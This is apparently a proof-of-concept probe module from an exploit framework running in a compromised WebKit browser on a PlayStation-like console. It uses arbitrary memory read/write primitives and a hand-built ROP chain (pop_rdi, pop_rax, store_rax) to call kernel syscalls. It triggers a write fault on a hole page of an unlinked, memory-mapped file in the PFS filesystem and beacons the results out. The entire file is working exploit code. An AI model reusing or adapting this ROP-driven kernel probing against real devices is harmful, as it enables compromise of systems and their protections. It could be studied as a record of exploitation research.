// probe271 — PFS write fault on a hole page of an unlinked/closed inode.
// R0: open
// R1: ftruncate 0x2000; write page 0 only (page 1 is a hole)
// R2: mmap(MAP_FIXED @0x30000000, 0x2000, RW, SHARED); unlink; close;
//     raw write 0x4141.. to page 1 -> write fault on the unlinked inode, PFS
//     must allocate a block and update the size.
// finish: read page 1 back.
const P271_PATH = '/user/system/webkit/webbrowser/p271_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);
const P271_MAP = 0x30000000;
const P271_PAGE1 = 0x30001000;

globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

let P271_path = 0, P271_buf = 0;
let P271_fd = -1, P271_mmap = -2, P271_unlink = -2, P271_close = -2, P271_msync = -2;

function P271_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P271_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function poc_prepare() {
  P271_path = P271_str(P271_PATH);
  P271_buf = malloc(0x100);
  for (let i = 0; i < 0x100; i++) write8(P271_buf + i, 0x42);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P271_path, 0x202, 0x1c0], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  if (round === 1) {
    const fdN = P271_prev(1);
    P271_fd = fdN === null ? -1 : Number(fdN);
    return [
      { rax: 480, address: t.syscall_wrapper, args: [P271_fd, 0x2000], tag: 'grow' },
      { rax: 476, address: t.syscall_wrapper, args: [P271_fd, P271_buf, 0x100, 0], tag: 'pw0' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fd = P271_fd;
  return [
    { rax: 477, address: t.syscall_wrapper, args: [P271_MAP, 0x2000, 3, 0x11, fd, 0], tag: 'mmap' },
    { rax: 10, address: t.syscall_wrapper, args: [P271_path], tag: 'unlink' },
    { rax: 6, address: t.syscall_wrapper, args: [fd], tag: 'close' },
    { raw: [
      t.pop_rdi, P271_PAGE1,
      t.pop_rax, 0x4141414141414141n,
      t.store_rax,
    ], tag: 'mapwrite1' },
    { rax: 65, address: t.syscall_wrapper, args: [P271_MAP, 0x2000, 4], tag: 'msyncSync' }, // MS_SYNC -> putpages
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 3; }
function poc_finish() {
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  P271_mmap = g(1); P271_unlink = g(2); P271_close = g(3); P271_msync = g(4);
  let p1 = '', rerr = '';
  try {
    const b = read_memory(P271_PAGE1, 0x10, 'P271_P1');
    for (let i = 0; i < 0x10; i++) p1 += ('0' + b[i].toString(16)).slice(-2);
  } catch (e) { rerr = String((e && e.message) || e).slice(0, 40); }
  beacon('P271', `mmap=0x${P271_mmap.toString(16)}|unlink=${P271_unlink}|close=${P271_close}|msync=${P271_msync}|p1=${p1}|rerr=${rerr}`);
}
